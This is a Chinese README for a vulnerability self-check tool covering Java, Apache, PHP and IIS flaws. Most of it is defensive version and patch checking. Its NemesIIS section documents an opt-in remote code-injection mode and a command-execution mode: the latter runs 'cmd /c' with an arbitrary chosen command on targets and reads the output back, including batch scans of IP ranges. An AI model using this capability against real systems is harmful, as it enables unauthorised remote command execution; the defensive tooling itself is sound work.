Java 专项可以输出文本或 CSV，也可加入应用目录名线索：

```bash
x2shell-check collect --java-command --java-apps /opt --format csv > java-audit.csv
x2shell-check collect --java-command --java-no-processes --java-cpuinfo ./cpuinfo --java-root /opt/jdks
```

离线 CPU 文件只用于安装盘点，不与当前主机 CPUID 混用。显式指定 `--java-assume-flags-effective` 时，无法实测的进程可在映像身份确认后用标准 Java 启动器参数估算，报告区分估算和生效参数。macOS 可运行 `collect --java-command` 做启动器降级盘点，运行映像与生效参数保持未知。

指定可信 Java 启动器做独立版本门禁，或运行内置固定样本：

```bash
x2shell-check collect --java-path /opt/jdk/bin/java --fail-on-risk
x2shell-check collect --demo --format txt
```

版本门禁默认只执行指定启动器的 `-version`。如需对照新启动 JVM 的参数与来源，可加 `--java-default-flags`。如需读取运行服务的生效参数，使用 Bash `--jcmd` 或 Rust `--java-attach`。演示使用合成数据，可输出 JSON、文本或 CSV。

Linux 的 Java 专项按实际 `libjvm.so` 查已安装的 RPM、DEB 或 APK 包。软件包补丁参考、生效 JVM 构建和进程映射身份分别报告。Debian/Ubuntu 可显式加 `--java-package-details` 读取本机 APT 缓存候选和 changelog；查询不会刷新仓库或安装软件。两端也盘点当前账号 SDKMAN、Gradle 缓存中的常见 JDK 布局。自定义 Maven 工具链、CI 目录或镜像挂载点请用 Bash `--root` 或 Rust `--java-root` 指定。 [Java4Shell 核验说明](docs/java4shell-review.md)

### Apache2Root（CVE-2026-119618）

```bash
# 单项 Bash 检查，批量模式也包含此项
bash scripts/x2shell-check.sh --apache2root --json
# Rust 主机采集，--middleware 也会启用此项
x2shell-check collect --apache2root > apache-report.json
```

Apache 官方披露的 httpd 影响范围为 `2.4.55–2.4.70`，`2.4.71` 发布修复。独立发布的 `mod_h2 2.0.8–2.0.42` 也在影响范围内，单独核对模块的版本和发行包回补。主机报告包括可见进程、主程序版本、`mod_http2.so` 映射、可识别的模块版本及标准磁盘配置中的 `Protocols` 和 `LoadModule` 线索。

Rust 网页检查从常规响应保存 Apache 版本、`h2/h2c` 声明和该次连接的实际协议。HTTP/1.1 响应只说明该次连接的协议，无法覆盖其他虚拟主机、监听地址或代理后的实例。`apache2root.http2_screening` 会在版本命中且本次使用 HTTP/2 时提示优先核验，证据不足时列出原因。独立安装的 mod_h2 版本与发行包回补仍需主机核验。 [Apache 官方安全公告](https://httpd.apache.org/security/vulnerabilities_24#CVE-2026-119618) · [mod_http2 文档](https://httpd.apache.org/docs/2.4/mod/mod_http2.html)

### NemesIIS（CVE-2026-142748）

微软 2026 年 12 月 8 日随月度更新修复，归类为代码生成控制不当（CWE-94），CVSS 3.1 为 9.8。缺陷位于 .NET Framework 上经典 ASP.NET 的运行时编译管线：请求路径中的编码引号与行分隔符可以跳出编译器伪指令，把攻击者内容注入动态编译生成的源码，单个未认证请求即可触发。ASP.NET Core / .NET 5+ 不受影响；仅 `Microsoft-HTTPAPI` 响应头可能来自 HTTP.sys 前置，不能直接当作 IIS 站点。

网页检查从常规响应保存 `Microsoft-IIS`、`Microsoft-HTTPAPI`、`X-AspNet-Version`、`X-AspNetMvc-Version`、会话 Cookie 名称、`__VIEWSTATE` 和 Exchange / SharePoint 等产品线索。3.5 分支的 `X-AspNet-Version` 自带 build 号，可与 `2.0.50727.9192` 参考线比较；`4.0.30319` 只是 CLR 版本，4.6.2 到 4.8.1 完全相同，因此 4.x 一律标记为“补丁级别未知”，需服务器侧核对 `mscorlib.dll` 的 ProductVersion 与站点 `targetFramework`。

NemesIIS 的检查分三层：被动指纹、注入验证与命令执行验证。被动指纹只复用本次扫描已有的 GET 响应，不额外发请求；注入验证包含基线、路径前置条件与逐目录注入；命令执行验证在授权目标上启动 `cmd /c` 并读回 stdout/stderr，作为漏洞确实可利用的直接证据。后两层都须管理员允许并逐次确认授权。命令行参数与网页选项一一对应：

| 参数 | 作用 | 默认 |
| --- | --- | --- |
| `--probe-nemes-iis` | 被动指纹，只复用已有响应，不额外发请求 | 关闭 |
| `--nemes-poc` | 允许本次注入验证；还须同时给出 `--nemes-poc-ack` | 关闭 |
| `--nemes-poc-ack` | 本次运行的授权确认，不能写入配置或在线策略 | — |
| `--nemes-poc-page <path>` | 注入验证（含三条路径前置条件）使用的页面路径 | 自动选取 |
| `--nemes-poc-host <host>` | 覆盖注入请求的 `Host` 头 | 按目标推导 |
| `--nemes-poc-dots <n>` | 注入路径中 `...` 的穿越段数，1–32 | 8 |
| `--nemes-winsxs <dir>` | 覆盖 WinSxS 候选目录，可重复；也接受 `Windows/WinSxS/<dir>/default.aspx` 完整相对路径（参考实现 `--page-path`） | 配置或内置 51 条 |
| `--nemes-versions <file>` | 服务器侧版本核对文件；CLI 只接受文件路径 | 无 |
| `--nemes-poc-verify-tls` | 强制校验 TLS 证书链 | 默认跳过校验 |
| `--nemes-poc-insecure-tls` | 显式跳过 TLS 证书校验（与默认相同） | 跳过 |
| `--no-fallback` | 关闭 https 失败回退 http | 开启回退 |
| `--nemes-poc-dump` | 只打印注入请求模板，不发包 | — |
| `--nemes-technique <name>` | 注入技术：`universal` / `page-cookieless` / `page` | universal |
| `--nemes-max-segment <n>` | http.sys 段长度上限，按解码后长度校验，1–4096 | 260 |
| `--nemes-stop-on-first` | 首个候选落点失败后停止 | 关闭 |
| `--nemes-nonce <text>` | 固定 canary（字母数字，最多 64 位），便于复现 | 每次随机 |
| `--nemes-exec` | 允许本次命令执行验证；还须同时给出 `--nemes-exec-ack` | 关闭 |
| `--nemes-exec-ack` | 本次运行的命令执行授权确认，不能写入配置或在线策略 | — |
| `--nemes-exec-cmd <cmd>` | 要执行的命令（`check` 的附加选项） | whoami |
| `--read-retries <n>` | 命令输出读回重试次数，1–10 | 3 |
| `--read-delay <ms>` | 命令输出重试间隔，0–5000 | 500 |
| `--nemes-timeout <s>` | 原始注入/执行请求超时秒数，1–120 | 15 |
| `--ports <list>` | 裸 IP / CIDR 展开端口，逗号分隔 | 10 个常用端口 |
| `--proxy <url>` | 扫描 HTTP 请求经 http/https 代理发送，也接受 `host:port` | 直连 |
| `--proxy-env` | 读取 `HTTPS_PROXY` / `HTTP_PROXY` / `ALL_PROXY` | 关闭 |
| `--noproxy` | 忽略配置与环境的代理，直连目标 | — |
| `--input <file>` | 追加目标清单，每行一个 URL、IP、CIDR 或 IP 段，`#` 开头为注释 | 单目标 |
| `--concurrency <n>` | 批量目标并发，1–32；同时写入本次 `nemes_poc.concurrency` | 1 |
| `--json` | 输出 JSON | 文本 |

独立的命令执行子命令 `nemes-exec` 接受同一组 NemesIIS 参数和 `--cmd`，退出码为 `0` 未确认、`1` 命令执行确认、`2` 参数/配置错误、`3` 验证失败或未知。

```bash
# 1) 被动指纹（只复用本次响应，不额外发请求）
x2shell-check check https://portal.example.com/login.aspx --probe-nemes-iis --json

# 2) 完整注入验证：两个参数缺一不发请求
x2shell-check check https://portal.example.com/login.aspx --probe-nemes-iis --nemes-poc --nemes-poc-ack --json

# 3) 服务器侧版本核对：每行 host<TAB>4.8.4813.0 或 host<TAB>release=528372
x2shell-check check https://portal.example.com/login.aspx --probe-nemes-iis --nemes-versions nemes-versions.txt --json

# 4) 覆盖目标专属的 WinSxS 目录名（可重复；替换整张候选表）
x2shell-check check https://portal.example.com/ --probe-nemes-iis --nemes-poc --nemes-poc-ack \
  --nemes-winsxs amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c

# 5) 页面、Host 头、穿越段数、TLS 与协议回退
x2shell-check check https://portal.example.com/ --probe-nemes-iis --nemes-poc --nemes-poc-ack \
  --nemes-poc-page /owa/auth/logon.aspx --nemes-poc-host mail.example.com \
  --nemes-poc-dots 10 --nemes-poc-verify-tls --no-fallback

# 6) 批量目标（每行一个 URL，# 开头为注释）
x2shell-check check https://portal.example.com/ --input targets.txt --concurrency 4 \
  --probe-nemes-iis --nemes-poc --nemes-poc-ack

# 7) 只看注入模板（Host 用占位符，不发包）
x2shell-check check https://portal.example.com/ --nemes-poc-dump --nemes-poc-page /login.aspx

# 8) 本地靶场：四种判定分支的自测与演示，只监听回环地址
x2shell-check nemes-self-test
x2shell-check nemes-lab vuln --port 18443
x2shell-check check http://127.0.0.1:18443/ --probe-nemes-iis --nemes-poc --nemes-poc-ack --json

# 9) 命令执行验证：读回 stdout/stderr 才算确认；两个授权参数缺一不发请求
x2shell-check check https://portal.example.com/ --nemes-exec --nemes-exec-ack --nemes-exec-cmd whoami --json
x2shell-check nemes-exec https://portal.example.com/ --nemes-exec-ack --cmd whoami --json

# 10) 目标展开：CIDR / IP 段 / 裸 IP × 端口，Web 页面同样支持
x2shell-check check 192.168.10.0/28 --ports 80,443,8080 --nemes-poc --nemes-poc-ack
x2shell-check check 192.168.10.10-192.168.10.20 --ports 443 --probe-nemes-iis
x2shell-check check 192.168.10.5 --proxy http://127.0.0.1:7890 --json
```

命令行与网页的差异：

- CLI 读取 `--config` 指定的 `config.json`；后台在线设置保存在 SQLite，只作用于网页扫描，不会改变 CLI 行为。`init` 生成的配置已包含 51 条 WinSxS 候选和 `nemes-versions.txt` 路径。
- 网页的“服务器侧版本核对”支持直接粘贴文本，随本次扫描生效；CLI 只接受 `--nemes-versions` 文件路径（相对当前目录）。
- `--nemes-winsxs` 传一个目录名就用一次；只要给出，就整体替换配置/内置候选表。
- 注入验证在 CLI 中由 `--nemes-poc` 允许、`--nemes-poc-ack` 确认；网页中则由管理员策略允许、操作者每次勾选，两者都不接受持久化的 `ack`。
- `--concurrency` 是批量目标并发，同时写入本次 `nemes_poc.concurrency`；默认值 1 会覆盖配置文件中的值，单目标时它不影响注入过程。

退出码：`0` 达到上游基线，`1` 疑似受影响、注入确认或命令执行确认，`2` 参数/配置错误，`3` 未知；批量时取最严重的一条。

传输与默认值与参考实现对齐：跳过 TLS 证书校验（`--nemes-poc-verify-tls` 收紧）、`https` 握手失败回退 `http`（`--no-fallback` 关闭）。回环与链路本地目标默认允许（`allow_local_targets`），因此可以直接对本地靶场、本机 IIS 做完整验证；云厂商元数据地址（`169.254.169.254`、`100.100.100.200`、`168.63.129.16`、`fd00:ec2::254`）始终拒绝。

仓库根目录的 `nemes-versions.txt` 是版本核对模板：每行 `主机<TAB>版本或 release=键`，示例行默认全部注释，只有注释的文件不会改变判定。填写实际主机后重新扫描即可把“疑似受影响”折算为“确实受影响 / 不受影响”；管理员页面和开发者页面都可下载该模板，后台 IIS 分组中可修改文件路径，发布包也会附带该模板。

仓库根目录的 `nemes-winsxs.txt` 是 WinSxS 目录名默认候选表（51 条，与 `scripts/CVE-2026-142748/winsxs.txt` 同步，按 amd64 优先、现役 Server 优先排序）。`init` 会把这 51 条写入 `config.json` 的 `nemes_poc.winsxs`，因此默认配置就带有完整候选；该字段留空时回到内置默认，`--nemes-winsxs` 或后台 IIS 分组可按目标补充/覆盖。管理员页面和发布包都提供该候选表。

页面的 NemesIIS 可选检查直接暴露探测页面、Host 头、注入深度、并发参数、注入技术、段长度上限、固定 nonce、读回重试、协议回退、证书校验与命令执行；命令执行需管理员在后台额外允许，并由操作者每次勾选授权。目标框支持域名、URL、裸 IP、CIDR 与 IP 段，端口框决定裸 IP/CIDR 的展开端口。运行中的任务可点击“停止”，当前请求结束后不再发起新目标；页面下方列出最近 30 条任务，可直接切回查看。服务器侧版本核对可在扫描前粘贴 `host<TAB>版本或 Release` 行，随本次扫描生效，不写回策略；版本只能解释已有响应，不发送请求。结果区提供目标统计、关键字筛选和“复制受影响清单”，便于批量复核。相关选项与参考实现的界面组织对齐，授权仍采用“管理员允许 + 本次确认”两层条件。

**四段式能力**（与参考实现 Ta0ing/EMN_NemesIIS 对齐）：

1. **指纹**：`Microsoft-IIS`、`Microsoft-HTTPAPI`、`X-AspNet-Version`、`X-AspNetMvc-Version`、会话 Cookie 名称、`__VIEWSTATE`、动态编译特征，以及 Exchange / SharePoint / WSUS / AD FS / RD Web / Citrix 产品线索。3.5 分支的 `X-AspNet-Version` 自带 build 号，可直接与 `2.0.50727.9192` 比较；`4.0.30319` 只是 CLR 版本，4.6.2–4.8.1 完全相同，因此 4.x 只能标记补丁级别未知。
2. **影响分层**：`CONFIRMED` / `LIKELY` / `NOT_AFFECTED` / `UNKNOWN` / `UNREACHABLE`，保留分支、修复线与理由。修复参考：3.5 `< 2.0.50727.9192`、4.6.2–4.7.2 `< 4.7.4152.0`、4.8 `< 4.8.4813.0`、4.8.1 `< 4.8.9366.0`（Windows 11 26H2 为 `< 4.8.10011.0`）；Release 键表 19 项可折算分支。服务器侧版本与站点结论分开：站点若不是经典 ASP.NET，即使同机 .NET 未打补丁也不改判站点结论。
3. **注入验证**（`--nemes-poc` + `--nemes-poc-ack`，或后台管理员允许 + 页面逐次勾选）：原始 socket 逐字节上送请求行（不经 reqwest / url 归一化，保留 `\`、`?`、`%E2%80%A8`、连续 `...`），先跑三条前置条件路径（基线、`/(X(A))/page`、`/<填充>/.../page`），再按 51 个 WinSxS `aspnet_webadmin` 目录名逐个尝试注入：

   - 注入体让目标在动态编译时执行 `Shared Sub New`，正文回写 `NEMESIIS-RCE:<主机名>`，响应头回写本次随机 canary `X-NemesiIS: <nonce>`；
   - 只有 canary 或正文标记出现才算 `INJECTION_CONFIRMED`（HTTP 200 不算证据）；500 且含编译错误特征 → `INJECTION_SUSPECT`；400/404/405 或与基线一致 → `PATCHED`；403/406/429/501 或命中 WAF 特征 → `BLOCKED`；
   - 命中即停，最大尝试次数为候选目录数；连接 reset / 超时会退避 800ms 重试一次；
   - 结果里保留实际请求行与响应采样（8 KiB），便于现场复核。
4. **命令执行验证**（`--nemes-exec` + `--nemes-exec-ack`，或后台允许执行 + 页面逐次勾选）：先发一条带 `X-C` 头的 spawn 请求，让目标启动 `cmd /c (<命令>) > %TEMP%\o 2> %TEMP%\e & echo NEMESIIS-END>>%TEMP%\o`，再发一条 `r.WriteFile(%TEMP%\o)` / `r.WriteFile(%TEMP%\e)` 请求读回输出。只有响应正文包含 `NEMESIIS-END` 才算 `EXEC_CONFIRMED`，并同时记录命令、stdout、stderr 与两条原始请求；未读回输出只标记 `EXEC_FAILED` / `EXEC_BLOCKED`，不据此认定“已修复”。Web 结果卡片直接展示执行输出，独立 `nemes-exec` 子命令可用于批量演示与回归。

安全边界：注入验证与命令执行验证默认完全关闭。网页需要 **管理员策略允许**（`nemes_poc.enabled` / `nemes_poc.exec_enabled`）与页面逐次勾选同时成立；CLI 需要 `--nemes-poc` 与 `--nemes-poc-ack`（或 `--nemes-exec` 与 `--nemes-exec-ack`）同时给出。`ack` 不允许写进运行时策略，避免“一次确认、长期生效”；命令只来自本次请求。TLS 校验默认跳过（与参考实现一致），需要时应显式 `--nemes-poc-verify-tls`。未复现一律为 `PATCHED` 语义、不把等级下调成“不受影响”；`INJECTION_SUSPECT` 只提示人工看错误页与 IIS 日志。演示与回归用 `nemes-self-test`（vuln / patched / core / waf 四种模式，全部在 127.0.0.1）。 [Searchlight Cyber 技术分析](https://www.slcyber.io/research/nemesiis-writeup) · [VulnCheck RCA](https://www.vulncheck.com/blog/cve-2026-142748-nemesiis)

### 可选运行实例与厂商补丁参考核验

```bash
# 独立启用，不执行 PHP 命令
x2shell-check collect --package-audit > host-report.json

# 与 CLI 配置及中间件采集一起使用
x2shell-check collect --php-command --package-audit --middleware --php-modules --ports > host-report.json
```

`--package-audit` 默认关闭。它从可见的 PHP-FPM/CGI 程序和 Apache/Nginx 等进程的 PHP 模块映射反查所属软件包，不使用 CLI 或 `php` 元包代替 Web 实例：

- Debian/Ubuntu 记录二进制包、源包、完整修订号，检查已安装修订号对应的官方归档来源及发行版代号，用 `dpkg --compare-versions` 比较源包修订号；候选更新的来源不能代替已安装包的来源。
- RHEL 记录包名、Epoch、Version、Release、架构、源 RPM、Vendor 和模块流；先比较 Epoch，再分别使用 RPM 原生规则比较 Version 与 Release。其他发行版或第三方仓库不能套用 RHEL 阈值。
- 对照进程映像/模块与磁盘文件的设备及 inode，发现已删除或替换的运行映像时提示重启复核；采集前后复核进程身份和映射。磁盘包已更新不等于运行程序已更新。
- 不同或未知挂载命名空间、根目录、进程变化、权限不足、来源不明、无适用规则均保留未知；容器应在对应环境采集。即使映像一致，也不能证明它服务于所提交的 URL。

参考规则见 [`rules/vendor-patches.json`](rules/vendor-patches.json)，涵盖 Debian 12/13、Ubuntu 所列 LTS/Pro 与当前发行版、RHEL 8.10 PHP 7.4 和 9.8 PHP 8.0 的特定范围。数据来自固定提交的外部参考表，保留公告链接与日期，**尚未独立核实全部厂商公告**。输出只表示 `meets_vendor_reference`（达到参考修订号）、`below_vendor_reference`（低于参考修订号）或 `unknown`，不会生成“已确认修复”。`running_patch_status` 只有在运行映像与磁盘一致且检查完整时才沿用参考匹配，否则为未知。主机报告导入后仍作为未经独立核验的材料展示，不提升远程结论。

本项最多检查 128 个相关进程、每进程 16 个映像/模块、32 个不同文件路径的软件包归属。规则来源及许可见 [`THIRD_PARTY_NOTICES.md`](THIRD_PARTY_NOTICES.md)。

## 可选 Web 中间件、PHP 模块与端口采集

PHP 命令、Java4Shell 主机核验、软件包核验、中间件、PHP 模块、端口与 Web 探测等采集开关**默认关闭**。不添加这些选项时，仅读取基础进程和包信息。页面“主机采集”区域可勾选功能，生成在目标主机手工执行的命令；不会通过网页远程执行系统命令。

```bash
# 仅识别 Web 中间件
x2shell-check collect --middleware > host-report.json

# 中间件 + PHP 模块线索 + 关联监听端口，不发送 Web 请求
x2shell-check collect --middleware --php-modules --ports > host-report.json

# 额外尝试本机监听端口的 HTTP/HTTPS GET
x2shell-check collect --middleware --php-modules --ports --web-probe > host-report.json

# 指定虚拟主机 Host/SNI、只尝试 HTTPS、指定只读路径和请求上限
x2shell-check collect --middleware --ports --web-probe \
  --web-host app.example.com --web-schemes https --web-path /index.php \
  --max-web-probes 8 > host-report.json
```

布尔开关均接受显式 `=true` / `=false`。模块、端口与 Web 功能需要 `--middleware`，Web 功能还需要 `--ports`；不满足依赖会给出错误，不会静默扩大采集。Web Host 用于虚拟主机和证书校验，不用于指定远端地址；IP Host 必须与已关联的本机连接地址一致。

也可复制 `collector.options.example.json`，修改布尔值后使用：

```bash
x2shell-check collect --options collector.options.example.json --web-probe=false > host-report.json
```

命令行显式值覆盖文件。采集器配置与服务端 `config.json` 分开，示例文件包含采集开关、nginx_path、php_binary、web_host、web_path、web_schemes、max_web_probes。

检测范围与证据边界：

- 识别可见的 Apache/httpd、Nginx、Tengine、LiteSpeed、Lighttpd、FrankenPHP 和 PHP-FPM 进程，以及 PATH/常见路径中的已安装程序。Nginx 名称运行的 Tengine 可结合安装路径和版本识别；已安装不等于正在运行。
- 中间件盘点复用 Apache、NGINX/Tengine 的静态二进制版本证据。`--php-modules` 从进程 maps 检查 PHP 动态库，不启动中间件命令或加载模块。没有 PHP 映射时，PHP-FPM 使用情况仍需复核。
- 通过 `/proc/PID/fd` 中 socket inode 与该 PID 网络命名空间的 tcp/tcp6 LISTEN 表关联 **TCP** 监听端口，不做端口范围扫描。仅在进程身份未变化、网络命名空间与采集器相同、地址确认属于本机时才尝试 Web GET。容器内端口需在对应容器/命名空间采集；Unix socket、UDP、隐藏/无权限进程不在 TCP 探测覆盖内。
- Web 开关默认关闭；开启后默认分别尝试 HTTP/HTTPS，每次只 GET 指定路径，不跟随跳转、不使用环境代理、不传递自查台凭据、不尝试 FastCGI 端口、不扫描额外端口，TLS 校验保持开启。默认最多 16 次尝试，可设 1–64；每次请求最长 4 秒，只保留最多 16 KiB 正文用于指纹识别，不保存 Cookie 值。普通 GET 仍需选择只读业务入口。
- 通配监听地址转为本机回环连接；明确绑定的地址需出现在本机地址信息中。共享监听、SO_REUSEPORT 或反向代理可能使响应来自其他 worker/后端，端口归属不等于响应实例证明。证书/虚拟主机可能需要正确 web_host；TLS、权限、命名空间、进程退出等失败会保留未知/跳过原因，不认定为安全或未使用 PHP。
- 最多深查 128 个中间件进程，每个进程最多枚举 8,192 个 FD，整次中间件巡检共 32,768 个 FD。TCP 表按网络命名空间复用，最多读取 16 组 TCP/TCP6 表。预算用尽或权限不足时，端口证据标记为不完整。

导入后，开发者当前结果和管理员历史中会显示中间件、PID、PHP 模块线索、关联端口和本机 Web 观测。JSON/CSV 保留同一份主机证据，仍标为“开发者提交，未经独立核验”，不会自动提升远程漏洞结论。

## 扩展证据与复核

结果的 `assessment` 包含 Web 服务器声明、SAPI、multipart、upload_progress、版本维护状态、补丁状态和复核优先级。每项包含 `status`、`source`、`confidence`、`detail`；`sources` 指向两份 PHP 官方 GHSA。Apache/nginx 头不能确定 SAPI；GET 页面中的 multipart 表单和上传进度字段仅是线索，没有线索则保持“未知”，不会推断为关闭。EOL 单独显示，补丁状态仍可为未知。

### 可选 multipart 可达性检查

在后台允许 `probe_multipart`，或初次在 `config.json` 中设置 `"probe_multipart": true` 并重启；开发者还需为本次扫描勾选该选项。独立 CLI 按其配置启用。真正启用时，只在最终 GET 成功后对同一 URL 额外发送一次约百字节的普通表单 POST，重新校验 DNS/范围并固定连接 IP。不含文件、上传进度字段、嵌套数据或漏洞载荷，不跟随 POST 重定向；保留 TLS 验证且不传递自查台凭据。请只对允许普通表单 POST 的业务页面开启，常规 POST 也可能产生业务副作用。

2xx 仅记为“收到响应，未确认 PHP 解析”，405/415 记为“当前请求被拒绝”，其他状态或错误保持未知；500、超时等不会提升为漏洞成立。POST 的 IP、URL、时间与状态单独记录。此检查不验证 upload_progress，也不执行内存压力或会话污染探测。

### 主机材料与手工复核

Web 界面可导入 collect 报告，或不选文件直接填写手工复核：Web SAPI、upload_progress 开关、补丁厂商/来源、软件包完整修订号、厂商公告链接、实例归属说明。所有内容始终标为“开发者提交，未经独立核验”；“已修复/未修复”只是提交人的声明，不自动提升远程结论。HTTP API 为 `POST /api/reports`，除 `target` / `report` 外可附 `review` 对象，例如：

```json
{
  "target": "https://app.example.com/",
  "report": {"schema": "php-selfcheck-host/v1"},
  "review": {
    "sapi": "fpm-fcgi",
    "upload_progress": "disabled",
    "patch_status": "fixed_claimed",
    "patch_vendor": "Your Linux/LTS vendor",
    "package_revision": "实际软件包完整修订号",
    "advisory_url": "https://vendor.example/security/advisory",
    "notes": "实际实例标识、配置核对时间和修复依据"
  }
}
```

已有受认证内部管理入口可在完成权限检查后，定义 `PHP_SELFCHECK_AUTHORIZED=true` 并 include `tools/web-runtime-report.php`，下载只含选定配置的运行时 JSON 后导入。助手未获得这个常量授权时直接拒绝访问；不要部署为公开诊断接口。通过 Web 执行才能取得该请求实例的 SAPI/配置，通过 CLI 执行得到的仍仅代表 CLI。报告不包含所有 worker，也没有签名或实例归属证明。

导入材料通过**同一账号、相同标准化目标 URL**关联，最新 5 份以 `host_evidence` 附在记录和导出中，包含导入时间；这是展示时关联，不会改写历史扫描结论。不同路径、不同账号和重定向后的其他目标不会自动拼接。

同一目标至少有两份包含运行时条目的材料时，结果增加 `host_comparison`：比较最近两份材料的 Web 版本及基线、Web SAPI、Web upload_progress、Web serialize_handler、CLI 版本和修复材料完整声明。SAPI 决定证据范围，报告中手写的 `scope` 不能把 `cli` 或 `phpdbg` 冒充成 Web 证据。对比结论只表示材料是否改善，`patch_independently_verified` 与 `exploitability_confirmed` 始终为 false。

官方说明：关闭 upload_progress 只阻断部分 session 路径，完整修复仍需包含两个漏洞完整补丁的 PHP 版本或已核实回补包。

- https://github.com/php/php-src/security/advisories/GHSA-w8hw-w9fx-j79w
- https://github.com/php/php-src/security/advisories/GHSA-6wmf-4rv5-p3rp
- https://github.com/NCSC-NL/php2shell

## 团队部署

默认仅允许本机 HTTP 试用。团队使用应由公司 HTTPS 反向代理终止 TLS，配置准确的 `public_origin`（无尾斜线、路径），并限制后端端口仅代理可达。非回环监听要求 HTTPS public_origin。参见 `nginx.conf.example`；自定义外部端口时确保 Host 带端口。使用低权限专用账号，独立保护状态目录，不要多人共享 admin 账号。

也可使用项目提供的 Dockerfile 从源码构建容器镜像：

```bash
docker build -t x2shell-check:local .
mkdir -m 700 state
# 先使用本机构建的二进制生成 state/config.json，并修改范围与 HTTPS public_origin。
# 将 state 所有权交给容器 UID/GID 10001，再运行：
docker run -d --name x2shell-check --restart unless-stopped \
  -p 127.0.0.1:8080:8080 -v "$PWD/state:/state" x2shell-check:local
```

## 规则与使用边界

截至 2026-10-23，已交叉核对 PHP 官方安全通告、php-src NEWS 与 CVE 记录，确认两个 CVE 和 8.2.35 / 8.3.36 / 8.4.27 / 8.5.12 修复基线。版本声明不等于实际运行版本，EOL 不等于没有回补补丁；实际实例与厂商补丁仍须核实。JSON 中的 `rule_provenance` 记录规则来源。

- PHP 公告：https://www.php.net/archive/2026.php#2026-10-21-5
- CVE：CVE-2026-109618、CVE-2026-109619

默认检测只发起指定入口的常规 GET；可选小型 multipart POST 见“可选 multipart 可达性检查”。远程扫描不执行目标主机命令、不发送漏洞利用载荷，不自动发现目录、phpinfo、FastCGI 或额外端口。“疑似受影响”需要核实回补补丁；“达到修复基线”“版本未知”“未发现特征”和“检测受阻”均不能证明无漏洞或已修复。提交只读业务页面，URL 中不要包含令牌。主机采集器仅在启用 `--php-command` 后运行已有 PHP 获取版本与选定配置；启用中间件采集时，也会运行相应程序的版本或模块查询命令，不接受网络用户提供任意命令。

## 可选上传进度基础观察

`probe_upload_progress` 默认关闭，可在服务器 JSON 或管理员配置面板允许；Web 开发者还须为本次扫描勾选“上传进度基础观察”。它独立于普通 `probe_multipart` 控制；两项都选会各增加一次 POST。仅响应头模式会跳过两项。

完整 GET 成功且未命中挑战/拦截后，只向最终 URL 发送一次小型 multipart：默认进度字段和固定 `.txt` 文件，内容为普通文本。没有 PHP 代码、序列化数据或自定义会话 ID，不带 GET 返回的 Cookie、不回读文件、不跟随 POST 跳转，也没有压力或故障请求。仍逐次检查范围/DNS、固定连接 IP 并验证 TLS。普通上传也可能保存文件或产生业务副作用，需选择允许这种测试的业务入口。

结果位于 `assessment.upload_progress_probe`，记录状态、时间、IP、GET 是否已有会话 Cookie、POST 是否出现 `PHPSESSID` 名称，始终不保存 Cookie 值。`session_cookie_hint` 仅表示看到了 Cookie，配置仍未知：业务 `session_start()`、代理或普通处理逻辑都可能产生它。没有 Cookie 也不能判定关闭，默认字段名可能被修改。此观察不改变 CVE 判定，`exploitation_verified` 保持 false。

主机/PHP/Web 报告同时采集 strict_mode、use_only_cookies、进度字段名、更新频率及最小间隔，供核对实际 Web 配置；不采集会话路径和会话内容。参见 [检测判据与离线证据](docs/php2shell-review.md)，其中说明社区判据的误报边界及已实现流程。

## 漏洞知识库

访问 `/knowledge` 可按 Apache HTTP Server、NGINX、Java/JVM 和 PHP 查找 CVE。组件索引可直达各漏洞的影响范围和主机复核依据。PHP 的链路、补丁覆盖、修复前后证据和来源放在该组件的深入分析内。

知识页无需登录，内容随服务发布。更详细的 PHP 复核说明见 [PHP2Shell 判据与证据](docs/php2shell-review.md)。

## 离线证据 PoC 与报告对比

`offline-poc` 用内置合成 JSON 验证六项证据规则。该命令不读取配置，不解析目标地址，不打开网络连接，不执行 PHP，也不构造 multipart、会话、LFI、OOM 或命令载荷：

```bash
x2shell-check offline-poc
x2shell-check offline-poc --json
```

六项规则覆盖 CLI/Web 隔离、版本线索边界、配置范围、SAPI 适用面、五链缺失证据和修复前后对比。JSON 的 `guarantees` 明确记录网络请求、目标连接、PHP 命令、漏洞载荷和漏洞触发均为 0；`chain_matrix` 为 A–E 五条链逐项列出前置、传播、防守点与缺失证据。

可离线比较两份 `php-selfcheck-host/v1` 报告，单份文件限制为 1 MiB：

```bash
x2shell-check compare-reports --before before.json --after after.json
x2shell-check compare-reports --before before.json --after after.json --json
```

命令只读取本地文件。达到上游版本基线、关闭 upload_progress 或提交完整修复字段都不会变成独立验证。字段和合成样本说明见 [离线证据实验](docs/php2shell-review.md#离线证据实验)。

## 管理员在线配置

登录 `/admin` 后可在“扫描权限与程序配置”面板修改开关，或直接编辑配置 JSON。可在线维护 `allow_anonymous`、`allow_without_whitelist`、网段/域名/端口白名单、`probe_multipart`、`probe_upload_progress`、`probe_nemes_iis`、`nemes_poc`（含 WinSxS 候选）、`headers_only` 和 `collection_defaults`。支持只校验、保存生效、修订冲突保护和变更审计；失败时保留原配置。后台保存到 SQLite 的 `runtime_settings`，重启恢复并优先于启动文件中的对应字段，原 JSON 不被改写。恢复启动文件管理时，请停服务并备份数据库后删除该表中 `id=1` 的覆盖记录。

`probe_multipart` 在 Web 服务中表示管理员允许。开发者还须为本次扫描勾选“小型 multipart 可达性检查”，默认不选；未获允许的 API 请求会被拒绝。强制 `headers_only` 无法被开发者关闭，并跳过 multipart。独立 CLI `check` 继续使用命令配置文件的行为，不受运行中后台策略控制。

权限和范围变更用于后续请求、新提交任务；已经提交的任务固定使用当时快照，结果及审计记录包含 `settings_revision`。管理员收紧范围不会中断已有任务，紧急撤销请停止服务。特殊地址、DNS 固定、TLS 校验和限流仍由程序校验。

服务器配置 JSON 同样支持 `collection_defaults`，各项默认关闭。`collection_defaults` 包含 `php_command`、`java_command`、`java_attach`、`nginx2root`、`apache2root`、`package_audit`、`middleware`、`php_modules`、`ports`、`web_probe` 等布尔值，仅设置扫描页面所生成的本地采集命令默认选项；用户可修改本次采集选项。模块/端口/Web 需要中间件，Web 还需要端口采集。不远程运行采集命令，不能约束独立采集器。

部署地址、数据库路径、账号和密码由服务器配置及账号命令维护；后台只显示部署信息和账号名称，不返回密码或密码散列。特征 JSON 使用专门的特征库面板维护。配置面板支持的 JSON 是在线字段子集，可用文件导入完整部署 JSON：浏览器只提取在线字段，忽略账号、密码散列、部署路径和其他字段；也可导出当前在线字段 JSON 用于合并回服务器配置。不要把含凭据的完整配置粘贴到在线 JSON 文本框。

